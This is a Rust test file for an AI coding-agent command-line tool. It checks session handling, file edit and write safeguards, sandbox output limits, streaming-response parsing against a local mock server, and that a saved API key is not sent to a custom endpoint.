        SlashAction::Message { output, .. } => assert!(output.contains("tidak ditemukan")),
        other => panic!("expected missing skill message, got {other:?}"),
    }

    assert_eq!(session.toggle_skill("demo-skill"), Some(true));
    session.steer_queue.lock().unwrap().push_back("pending steer".into());
    assert!(matches!(
        dispatch_slash_command(&mut session, "/clear", Surface::Repl).await,
        SlashAction::Cleared { .. }
    ));
    assert!(session.active_skills.is_empty());
    assert!(session.steer_queue.lock().unwrap().is_empty());

    session.messages.push(ChatMessage::user("saved turn"));
    session.save(true);
    let saved_id = session.id.clone();
    assert_eq!(session.toggle_skill("demo-skill"), Some(true));
    session.steer_queue.lock().unwrap().push_back("stale steer".into());
    let resumed = session.resume(&saved_id);
    assert!(resumed.ok);
    assert!(session.active_skills.is_empty());
    assert!(session.steer_queue.lock().unwrap().is_empty());

    let main_sys = build_system_with_options(Path::new("/tmp"), &StubCtx, &LocalDemoSkills, &[], true);
    let subagent_sys =
        build_system_with_options(Path::new("/tmp"), &StubCtx, &LocalDemoSkills, &[], false);
    assert!(main_sys.contains("use the `subagent` tool"));
    assert!(!subagent_sys.contains("use the `subagent` tool"));
}

#[tokio::test]
async fn audit_infrastructure_and_cli_regressions() {
    use ferox::interfaces::cli::args::CliArgs;
    use ferox::interfaces::cli::container::create_llm_client;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    let tmp = std::env::temp_dir().join(format!("ferox-reg-{}", create_session_id()));
    fs::create_dir_all(&tmp).unwrap();
    let fs_tools = StdFsTools;

    // 1. fuzzy edit_file deleting a line must not leave a phantom blank line & must preserve CRLF
    let lf_file = tmp.join("lf.txt");
    fs::write(&lf_file, "a\n  b\nc\n").unwrap();
    let mut always_yes = |_: String| {
        Box::pin(async { true }) as std::pin::Pin<Box<dyn std::future::Future<Output = bool> + Send>>
    };
    let mut always_no = |_: String| {
        Box::pin(async { false }) as std::pin::Pin<Box<dyn std::future::Future<Output = bool> + Send>>
    };
    let ed1 = fs_tools
        .edit_file(&json!({"path": "lf.txt", "old_string": "    b", "new_string": ""}), &tmp, ferox::domain::policy::security::PermissionMode::Supervised, &mut always_yes, None)
        .await
        .unwrap();
    assert!(ed1.contains("edited lf.txt"), "ed1={ed1}");
    assert_eq!(fs::read_to_string(&lf_file).unwrap(), "a\nc\n");

    let crlf_file = tmp.join("crlf.txt");
    fs::write(&crlf_file, "a\r\n  b\r\nc\r\n").unwrap();
    let ed2 = fs_tools
        .edit_file(&json!({"path": "crlf.txt", "old_string": "    b", "new_string": ""}), &tmp, ferox::domain::policy::security::PermissionMode::Supervised, &mut always_yes, None)
        .await
        .unwrap();
    assert!(ed2.contains("edited crlf.txt"), "ed2={ed2}");
    assert_eq!(fs::read_to_string(&crlf_file).unwrap(), "a\r\nc\r\n");

    // 2. write_file requires overwrite confirmation for non-UTF-8 binary files
    let bin_file = tmp.join("blob.bin");
    fs::write(&bin_file, [0xffu8, 0xfe, 0x00, 0x01]).unwrap();
    let bin_out = fs_tools
        .write_file(&json!({"path": "blob.bin", "content": "text"}), &tmp, ferox::domain::policy::security::PermissionMode::Supervised, &mut always_no, None)
        .await
        .unwrap();
    assert!(bin_out.contains("CANCELLED"), "bin_out={bin_out}");
    assert_eq!(fs::read(&bin_file).unwrap(), vec![0xffu8, 0xfe, 0x00, 0x01]);

    #[cfg(unix)]
    {
        // 3. read_file rejects non-regular device files immediately without hanging
        let dev_out = fs_tools
            .read_file(&json!({"path": "/dev/null"}), Path::new("/dev"))
            .unwrap();
        assert!(dev_out.contains("not a regular file"), "dev_out={dev_out}");

        // 4. os_sandbox max_bytes terminates SIGTERM-ignoring process groups quickly via SIGKILL
        let t0 = Instant::now();
        let out = OsShellRunner
            .exec_direct(
                "trap '' TERM; while true; do echo 1234567890; done",
                &tmp,
                4_000,
                2048,
                None,
            )
            .await;
        assert!(out.contains("output exceeded 2KB"), "out={out}");
        assert!(t0.elapsed() < Duration::from_secs(3), "max_bytes hung: {:?}", t0.elapsed());
    }

    // 5. OpenAiClient SSE handles extreme tool_calls index, missing continuation index, multi-line data & --base-url key isolation
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let seen_req = Arc::new(Mutex::new(String::new()));
    let seen_req_srv = seen_req.clone();
    let server = tokio::spawn(async move {
        let (mut sock, _) = listener.accept().await.unwrap();
        let mut buf = [0u8; 8192];
        let n = sock.read(&mut buf).await.unwrap_or(0);
        *seen_req_srv.lock().unwrap() = String::from_utf8_lossy(&buf[..n]).into_owned();
        let sse_body = concat!(
            "data: {\"choices\":[{\"delta\":{\"tool_calls\":[{\"index\":999999999,\"id\":\"bad\",\"function\":{\"name\":\"oops\",\"arguments\":\"\"}}]}}]}\n\n",
            "data: {\"choices\":[{\"delta\":{\"tool_calls\":[{\"index\":0,\"id\":\"call_1\",\"function\":{\"name\":\"read_file\"}}]}}]}\n\n",
            "data: {\"choices\":[{\"delta\":{\"tool_calls\":[{\"function\":{\"arguments\":\"{\\\"path\\\":\\\"a.txt\\\"}\"}}]}}]}\n\n",
            "data: {\"choices\":[{\"delta\":{\n",
            "data: \"content\":\"ok\"},\"finish_reason\":\"tool_calls\"}],\"usage\":{\"prompt_tokens\":3,\"completion_tokens\":2,\"total_tokens\":5}}\n\n",
            "data: [DONE]\n\n"
        );
        let resp = format!(
            "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            sse_body.len(),
            sse_body
        );
        let _ = sock.write_all(resp.as_bytes()).await;
    });

    let prefs = UserPreferences {
        provider: Some("openai".into()),
        model: Some("gpt-4o-saved".into()),
        api_key: Some("sk-openai-saved-secret".into()),
        ..Default::default()
    };
    let args = CliArgs {
        provider: None,
        model: None,
        api_key: None,
        base_url: Some(format!("http://{addr}/v1")),
        prompt: None,
        yes: false,
        no_stream: false,
        repl: false,
        resume: None,
        sandbox: false,
        setup: false,
        update: false,
        reset: false,
    };
    let client = create_llm_client(&args, &prefs).unwrap();
    assert_ne!(client.model(), "gpt-4o-saved");
    let (msg, usage) = client
        .chat(&[ChatMessage::user("hi")], None, true, None)
        .await
        .unwrap();
    let _ = server.await;
    let raw_req = seen_req.lock().unwrap().clone();
    assert!(
        !raw_req.contains("sk-openai-saved-secret"),
        "saved preset key leaked to custom --base-url:\n{raw_req}"
    );
    assert_eq!(msg.content.as_deref(), Some("ok"));
    assert_eq!(usage.total_tokens, 5);
    let tcs = msg.tool_calls.unwrap();
    assert_eq!(tcs.len(), 1);
    assert_eq!(tcs[0].id, "call_1");
    assert_eq!(tcs[0].function.name, "read_file");
    assert_eq!(tcs[0].function.arguments, "{\"path\":\"a.txt\"}");

    let _ = fs::remove_dir_all(&tmp);
}
